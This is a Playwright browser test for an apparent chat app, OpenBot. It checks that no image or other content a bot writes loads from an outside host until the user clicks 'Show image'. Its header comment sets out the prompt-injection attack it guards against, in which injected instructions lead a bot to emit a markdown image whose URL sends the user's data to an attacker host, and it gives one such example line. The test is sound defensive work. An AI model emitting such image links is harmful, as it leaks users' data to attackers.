import { afterAll, beforeAll, describe, expect } from "bun:test";
import { mkdirSync, readFileSync } from "node:fs";
import { join } from "node:path";
import type { Browser, Page } from "playwright-core";
import { expectSettled } from "../../tests/support/settled-read";
import { bundle } from "./artifacts-screens.harness";
import { BUNDLE_ORIGIN } from "./browser-bundle";
import { launchBrowserEngines } from "./browser-engines";
import { BROWSER_TEARDOWN_MS } from "./browser-teardown";
import { still } from "./page-still";
import { engines, style, THEMES } from "./press-at-once.harness";
import { test } from "./renderer-crash";

/**
 * Nothing a Bot wrote loads from another host until the person clicks Show image.
 *
 * A picture's address is a request to its host, made by the browser the moment the picture is
 * drawn. So a Bot whose instructions an attacker reached (a web page, an email, a document it read)
 * could write `![](https://attacker/x?d=<what it read>)` and the person's data left with the
 * request, no click asked. Claude closed it with a Show image button in 2023
 * (https://embracethered.com/blog/posts/2023/anthropic-fixes-claude-data-exfiltration-via-images/).
 *
 * Here, in Chromium and WebKit, light and dark: a reply in the conversation, a document, a deck, a
 * sheet, a dashboard, an SVG and a Mermaid diagram, and the interface components a Bot draws, each
 * naming pictures, styles, frames, videos and the rest on `outside.test` every way HTML, CSS, SVG,
 * Markdown and Mermaid allow (web-images-browser.fixture.tsx). Every request the page makes is
 * recorded. Before any click: not one reaches `outside.test`, and every picture of OpenBot's own
 * (its own address, an artifact's stored asset, `data:`) has loaded. Then Show image on the reply's
 * chart: exactly that picture is asked for, and drawn.
 *
 *   OPENBOT_APP_BROWSER=1 OPENBOT_APP_ENGINES=chromium,webkit bun test app/tests/web-images-browser.test.tsx
 *
 * With OPENBOT_APP_SHOTS=<dir>, the reply before and after the click and the document are saved in
 * each engine and theme.
 */
const asked = process.env.OPENBOT_APP_BROWSER === "1";
const shots = process.env.OPENBOT_APP_SHOTS;

const ORIGIN = "http://openbot.test";
const OUTSIDE = "https://outside.test";
const CHART = `${OUTSIDE}/chat-markdown.png?q=SECRET`;
const PICTURE = readFileSync(
  join(import.meta.dir, "..", "public", "apple-touch-icon.png"),
);

/**
 * OpenBot's own pictures in the fixture, each of which loads with no click: in a reply and an
 * interface, one on OpenBot's own address; in an artifact, its stored asset. (An artifact keeps only
 * its assets, `data:` and `https:` pictures, so it reads the same wherever it is exported to.)
 */
const OWN = [
  "/own/chat-markdown.png",
  "/own/chat.png",
  "/own/chat-picture.png",
  "/own/a2ui.png",
  `/api/artifacts/art_1/assets/${"a".repeat(64)}`,
];

const browsers: [string, Browser][] = [];
let script: string;

beforeAll(async () => {
  if (!asked) return;
  script = await bundle("web-images-browser.fixture.tsx");
  const playwright = await import("playwright-core");
  await launchBrowserEngines(
    playwright,
    process.env.OPENBOT_APP_ENGINES,
    browsers,
  );
}, 180_000);

afterAll(async () => {
  for (const [, browser] of browsers) await browser.close();
}, BROWSER_TEARDOWN_MS);

type Opened = {
  page: Page;
  outside: string[];
  ours: string[];
  errors: string[];
};

async function open(
  engine: string,
  theme: (typeof THEMES)[number],
): Promise<Opened> {
  const browser = browsers.find(([name]) => name === engine)?.[1];
  if (!browser) throw new Error(`no ${engine}`);
  // Tall, so that no picture waits for a scroll (a reply's pictures load lazily).
  const page = await browser.newPage({
    viewport: { width: 900, height: 9000 },
    colorScheme: theme,
    reducedMotion: "reduce",
  });
  const outside: string[] = [];
  const ours: string[] = [];
  const errors: string[] = [];
  page.on("pageerror", (error) => errors.push(String(error)));
  // Every request, from the page and every frame in it.
  page.on("request", (request) => {
    const url = request.url();
    if (url.startsWith(`${ORIGIN}/`)) ours.push(new URL(url).pathname);
    else if (
      !/^(data|blob|about):/.test(url) &&
      // The test's own build: the app's lazy chunks (browser-bundle.ts).
      !url.startsWith(`${BUNDLE_ORIGIN}/`)
    )
      outside.push(url);
  });
  await page.route(
    (url) =>
      !url.href.startsWith(ORIGIN) && !url.href.startsWith(BUNDLE_ORIGIN),
    (route) =>
      /\.png(\?|$)/.test(route.request().url())
        ? route.fulfill({ contentType: "image/png", body: PICTURE })
        : route.fulfill({ status: 204, body: "" }),
  );
  await page.route(`${ORIGIN}/**`, (route) => {
    const path = new URL(route.request().url()).pathname;
    if (path === "/screens.js")
      return route.fulfill({ contentType: "text/javascript", body: script });
    if (path.startsWith("/own/") || path.startsWith("/api/artifacts/"))
      return route.fulfill({ contentType: "image/png", body: PICTURE });
    if (path === "/")
      return route.fulfill({
        contentType: "text/html",
        body: `<!doctype html><html lang="en" class="${theme}" style="color-scheme: ${theme}"><head><meta charset="utf-8"></head><body class="bg-background"><div id="root"></div><script type="module" src="/screens.js"></script></body></html>`,
      });
    return route.fulfill({ status: 404, body: "" });
  });
  await page.goto(`${ORIGIN}/`);
  await page.getByRole("heading", { name: "Web pictures" }).waitFor();
  // Both Mermaid diagrams drawn: the document's and the diagram's own.
  await page.waitForFunction(
    () =>
      document.querySelectorAll('section[aria-label] [role="img"] svg')
        .length >= 2,
    undefined,
    { timeout: 20_000 },
  );
  await style(page);
  await page.waitForFunction(() =>
    [...document.images].every((image) => image.complete),
  );
  await still(page);
  return { page, outside, ours, errors };
}

async function shoot(page: Page, section: string, name: string) {
  if (!shots) return;
  mkdirSync(shots, { recursive: true });
  await style(page);
  await still(page);
  await page
    .getByRole("region", { name: section, exact: true })
    .screenshot({ path: join(shots, `${name}.png`) });
}

describe.skipIf(!asked)(
  "nothing a Bot wrote loads from another host before a click",
  () => {
    for (const engine of engines)
      for (const theme of THEMES)
        test(`every surface holds every web picture, ours load, and Show image loads only that one, in ${engine}, ${theme}`, async () => {
          const { page, outside, ours, errors } = await open(engine, theme);
          try {
            await shoot(
              page,
              "Conversation",
              `web-images-chat-before-${engine}-${theme}`,
            );
            await shoot(
              page,
              "Document",
              `web-images-document-${engine}-${theme}`,
            );

            expect(outside).toEqual([]);
            for (const path of OWN) expect(ours).toContain(path);
            // Every picture on the page with an address is one of ours, and it loaded.
            const drawn = await page.evaluate(() =>
              [...document.images].map((image) => ({
                src: image.currentSrc || image.src,
                alt: image.alt,
                loaded: image.naturalWidth > 0,
              })),
            );
            expect(
              drawn.filter(
                (image) =>
                  image.src !== "" &&
                  (!image.loaded ||
                    !(
                      image.src.startsWith(`${ORIGIN}/`) ||
                      image.src.startsWith("data:")
                    )),
              ),
            ).toEqual([]);
            expect(errors).toEqual([]);

            const chart = page.getByRole("figure", { name: "Revenue chart" });
            await chart.getByRole("button", { name: "Show image" }).click();
            const shown = page.getByRole("img", { name: "Revenue chart" });
            await shown.waitFor();
            await page.waitForFunction(
              () =>
                ((
                  document.querySelector(
                    'img[alt="Revenue chart"]',
                  ) as HTMLImageElement | null
                )?.naturalWidth ?? 0) > 0,
            );
            await still(page);
            await expectSettled(() => [...outside]).toEqual([CHART]);
            expect(
              await shown.evaluate(
                (image: HTMLImageElement) => image.naturalWidth > 0,
              ),
            ).toBe(true);
            // Every other picture from another host is still held.
            await expectSettled(() =>
              page.getByRole("button", { name: "Show image" }).count(),
            ).not.toBe(0);
            await shoot(
              page,
              "Conversation",
              `web-images-chat-after-${engine}-${theme}`,
            );
          } finally {
            await page.close();
          }
        }, 60_000);
  },
);
